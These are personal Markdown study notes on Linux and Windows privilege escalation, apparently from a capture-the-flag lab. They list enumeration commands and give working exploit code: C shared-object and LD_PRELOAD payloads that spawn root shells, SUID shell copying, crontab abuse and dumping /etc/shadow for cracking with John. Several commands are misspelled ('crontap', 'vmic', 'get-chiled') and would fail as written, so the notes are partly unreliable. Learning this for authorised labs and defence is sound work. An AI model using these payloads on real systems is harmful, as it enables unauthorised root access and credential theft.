
## Information Gathering 
### Manual En
1. users
		` whoami -  id  - net users`
2. Hostname 
	- `Hostname` Win & Lin
	- `Systeminfo` Win
	- `Uname -a`  &  `/etc/issue` & `/etc/*-release`
3. Enumerating Running Process and Services
	- `tasklist /svc` Win
	- `ps aux`
## En Network Information 

```powershell
route print #ip tables
netstat -ano #Opne Ports 
```
[[Nets (DNS, Ports)]] for more details


## En Scheduled Tasks

- `ls -lah /etc/cron*`
Ex
```bash
nano priv-shed.sh #chmod u+x /bin/sh
sudo nano /etc/crontap # add the file with root access 

```

## En installed apps
#### Services & Apps
1. Wind
```powershell
wmic product get  name,version , vendor
vmic qfe get caption , Description , hotFixID ,InstalledOn
-----# accesshk - tool
accesshk -uws "Everyone" "C:\Path\to\search"
# there a shell if the tool is unacceable code but i am very laze t write it 
get-chiled "C:" -R something :get-acl ------------
```

2. Linux ``
```bash
dpkg -l
-------Find
find / -writable -type d 2>/dev/null
find / -type f -perm -04000 -ls 2>/dev/null
```

#### Unmounted Disks
1. win  `mountvol`
2. Lin `mount`
- Devices Drivers and Kernel Modules
`drivequery.exe /v /fa `

lsmod
modinfo $name
or /sbin/modinfo
## Linux
THM Linux arena 
- suid 
```bash
find / -type f -perm -04000 -ls 2>/dev/null
sudo cp /bin/sh priv-shed.sh #the owner is root
chmod u+s priv-shed.sh # Set suid \ g+s for groups
./priv-shed.sh -p
```
- shared object injection
```bash
strace /SUID/binary 2>&1 | grep -i -E "open|access|no such file"
## Out
open("/home/user/.config/libcalc.so", O_RDONLY) = -1 ENOENT (No such file or directory)
#this a directory we can modify

```

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject() {
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}

#safe as libcalc.c
#**gcc -shared -o /home/user/.config/libcalc.so -fPIC /home/user/.config/libcalc.c**
```
## /etc/shadow
```bash
cat /etc/shadow > shads.txt
/opt/john/run/unshadow Rockyou.txt shads.txt unshad.txt

```

### Env variables
- `env_reset, env_keep+=LD_PRELOAD`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/sh");
}
```
- `gcc -fPIC -shared -o /tmp/pe.so shell.c -nostartfiles`
- `sudo LD_PRELOAD=/tmp/pe.so`


## Windows #win-priv
### Tools
- `Window-privesec-check` 
- `Waston` KDs - Knowledge based of known patches 
- `sherlock` **Miss-configurations**
- `powersploit/Privsec/PowerUp` **Token - Services - DLL Hijacking, etc**
- `Windows-Exploit-Suggester`
- `JAWS`
- `WinPEAS` **Beast**
- `rdesktop IP -g 95%`
### Insecure File Permissions 
`Powerup`
`\user> icacls.exe PATH ` `Everyone:<F>`
- Make a script add the user to admins group compile it and replace the old one with it
- sc start `<File>`

### Escalation via unquoted Paths
`c:/program file/file permision`
`c:/program.exe` the system will search for .exe in evey empty spaces 